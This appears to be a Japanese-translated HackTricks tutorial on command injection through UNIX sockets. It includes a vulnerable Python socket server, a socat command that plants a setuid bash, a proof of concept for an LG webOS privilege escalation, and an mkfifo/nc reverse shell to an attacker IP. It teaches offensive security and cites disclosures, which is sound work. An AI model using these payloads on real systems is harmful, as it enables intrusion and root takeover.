# <span class="translation-source-anchor" id="socket-command-injection"></span>ソケットコマンドインジェクション

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="socket-binding-example-with-python"></span>Pythonによるソケットバインドの例

次の例では、**UNIXソケットが作成され**（`/tmp/socket_test.s`）、**受信した**すべてのデータが`os.system`によって**実行されます**。実環境でこれを見かけることはないと思いますが、この例の目的は、UNIXソケットを使うコードがどのようなものか、また最悪のケースを想定して入力をどう扱うかを確認することです。

```python:s.py
import socket
import os, os.path
import time
from collections import deque

if os.path.exists("/tmp/socket_test.s"):
  os.remove("/tmp/socket_test.s")

server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
server.bind("/tmp/socket_test.s")
os.system("chmod o+w /tmp/socket_test.s")
while True:
  server.listen(1)
  conn, addr = server.accept()
  datagram = conn.recv(1024)
  if datagram:
    print(datagram)
    os.system(datagram)
    conn.close()
```

Pythonでコードを**実行**します。`python s.py`を実行し、ソケットがリッスンしていることを**確認**します。

```python
netstat -a -p --unix | grep "socket_test"
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
unix  2      [ ACC ]     STREAM     LISTENING     901181   132748/python        /tmp/socket_test.s
```

**悪用**

```python
echo "cp /bin/bash /tmp/bash; chmod +s /tmp/bash; chmod +x /tmp/bash;" | socat - UNIX-CLIENT:/tmp/socket_test.s
```

## <span class="translation-source-anchor" id="case-study-root-owned-unix-socket-signal-triggered-escalation-lg-webos"></span>ケーススタディ：root所有のUNIXソケットを介したシグナル起点の権限昇格（LG webOS）

一部の特権デーモンは、信頼できない入力を受け付け、特権操作をスレッドIDやシグナルに結び付ける、root所有のUNIXソケットを公開しています。プロトコルによって、権限のないクライアントが対象となるネイティブスレッドを指定できる場合、特権コードパスを実行させ、権限を昇格できる可能性があります。<sup>[[1]](#references)[[2]](#references)</sup>

一次報告と脆弱性開示では、次の手順が説明されています。<sup>[[1]](#references)[[2]](#references)</sup>

確認されたパターン：
- root所有のソケット（例：/tmp/remotelogger）に接続する。
- スレッドを作成し、そのネイティブスレッドID（TID）を取得する。
- TID（パック済み）とパディングをリクエストとして送信し、確認応答を受け取る。
- そのTIDに特定のシグナルを送信し、特権動作をトリガーする。

以下の簡略化されたPoCは、この手順を再現しています。<sup>[[1]](#references)[[2]](#references)</sup>
最小限のPoCスケッチ：

```python
import socket, struct, os, threading, time
# Spawn a thread so we have a TID we can signal
th = threading.Thread(target=time.sleep, args=(600,)); th.start()
tid = th.native_id  # Python >=3.8
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/tmp/remotelogger")
s.sendall(struct.pack('<L', tid) + b'A'*0x80)
s.recv(4)  # sync
os.kill(tid, 4)  # deliver SIGILL (example from the case)
```

これをrootシェルにつなげるには、名前付きパイプとncを組み合わせた簡単な方法が使えます。<sup>[[2]](#references)</sup>

```bash
rm -f /tmp/f; mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc <ATTACKER-IP> 23231 > /tmp/f
```

Notes:
- この種のバグは、権限のないクライアントの状態（TID）に由来する値を信頼し、それを特権シグナルハンドラーやロジックに結び付けることから発生します。<sup>[[1]](#references)</sup>
- ソケットで認証情報を検証し、メッセージ形式を検証するとともに、特権操作を外部から渡されたスレッド識別子から切り離して、堅牢化してください。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [webOSを脱獄して楽しむ（ただの遊びです）](https://ut.buglloc.com/2025/01/webos-jailbreak/)
- [2] [LG webOS TVのパストラバーサル、認証バイパス、デバイスの完全な乗っ取り（SSDによる開示）](https://ssd-disclosure.com/lg-webos-tv-path-traversal-authentication-bypass-and-full-device-takeover/)

{{#include ../../banners/hacktricks-training.md}}
